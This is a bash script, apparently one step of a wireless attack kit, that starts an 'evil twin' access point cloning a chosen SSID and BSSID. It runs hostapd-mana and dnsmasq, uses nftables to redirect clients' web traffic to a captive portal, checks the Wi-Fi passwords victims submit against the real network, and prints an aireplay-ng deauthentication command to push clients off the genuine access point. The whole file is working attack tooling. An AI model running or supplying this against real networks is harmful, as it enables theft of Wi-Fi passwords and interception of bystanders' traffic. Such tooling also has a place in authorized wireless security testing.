#!/usr/bin/env bash
# 03 start_evil_twin.sh — bring up the twin + DHCP/DNS + portal.
# Usage: sudo ./start.sh <ap_iface> <ssid> <channel> [check_iface] [real_bssid] [egress_iface]
# check_iface is a second (managed) radio used to validate submitted PSKs.
# egress_iface is the backhaul/uplink used for client masquerade (default: default route).
set -euo pipefail

AP=${1:?usage: $0 <ap_iface> <ssid> <channel> [check_iface] [bssid] [egress_iface]}
SSID=${2:?ssid required}
CH=${3:?channel required}
CHK=${4:-}
BSSID=${5:-}
EGRESS=${6:-}
if [[ -z "$EGRESS" ]]; then
  EGRESS=$(ip route show default 2>/dev/null | awk '/^default/{print $5; exit}' || true)
fi
HERE=$(cd "$(dirname "$0")" && pwd)
cd "$HERE/.."
mkdir -p out

for t in hostapd-mana dnsmasq nft python3; do
  command -v "$t" >/dev/null || { echo "[!] missing $t"; exit 1; }
done

sed -e "s/^interface=.*/interface=$AP/" \
    -e "s/^ssid=.*/ssid=$SSID/" \
    -e "s/^channel=.*/channel=$CH/" \
    "$HERE/hostapd-mana.conf" > out/hostapd-run.conf
if [[ -n "$BSSID" ]]; then
  echo "bssid=$BSSID" >> out/hostapd-run.conf
fi
sed -e "s/^interface=.*/interface=$AP/" "$HERE/dnsmasq.conf" > out/dnsmasq-run.conf

cleanup() {
  echo "[*] tearing down"
  kill "${HPID:-0}" "${DPID:-0}" "${SPID:-0}" 2>/dev/null || true
  nft delete table inet twin 2>/dev/null || true
  ip addr flush dev "$AP" 2>/dev/null || true
  iw dev "$AP" set type managed 2>/dev/null || true
  ip link set "$AP" up 2>/dev/null || true
}
trap cleanup EXIT INT TERM

ip link set "$AP" down
iw dev "$AP" set type __ap
ip link set "$AP" up
ip addr add 10.13.37.1/24 dev "$AP"

nft add table inet twin
nft 'add chain inet twin pre { type nat hook prerouting priority -100; }'
nft 'add chain inet twin post { type nat hook postrouting priority 100; }'
nft add rule inet twin pre ip daddr 10.13.37.1 tcp dport { 80, 443 } redirect to :8080
if [[ -n "$EGRESS" && "$EGRESS" != "$AP" ]]; then
  nft add rule inet twin post ip saddr 10.13.37.0/24 oifname "$EGRESS" masquerade
else
  [[ -n "$EGRESS" ]] && echo "[!] egress=$EGRESS equals AP iface; masquerade skipped" \
    || echo "[!] no default route: clients get portal only, no internet (set egress_iface)"
fi

dnsmasq -C out/dnsmasq-run.conf --no-daemon > out/dnsmasq.log 2>&1 & DPID=$!
python3 "$HERE/portal/server.py" --port 8080 --ssid "$SSID" \
  ${CHK:+--check-iface "$CHK"} > out/portal.log 2>&1 & SPID=$!
hostapd-mana out/hostapd-run.conf > out/hostapd.log 2>&1 & HPID=$!

echo "[+] twin up ssid=$SSID ch=$CH iface=$AP pid=$HPID; portal log: out/portal.log"
echo "[*] Ctrl-C to stop. Deauth the real BSSID to pull clients over:"
[[ -n "$BSSID" ]] && echo "    sudo aireplay-ng -0 5 -a $BSSID $AP"
wait $HPID
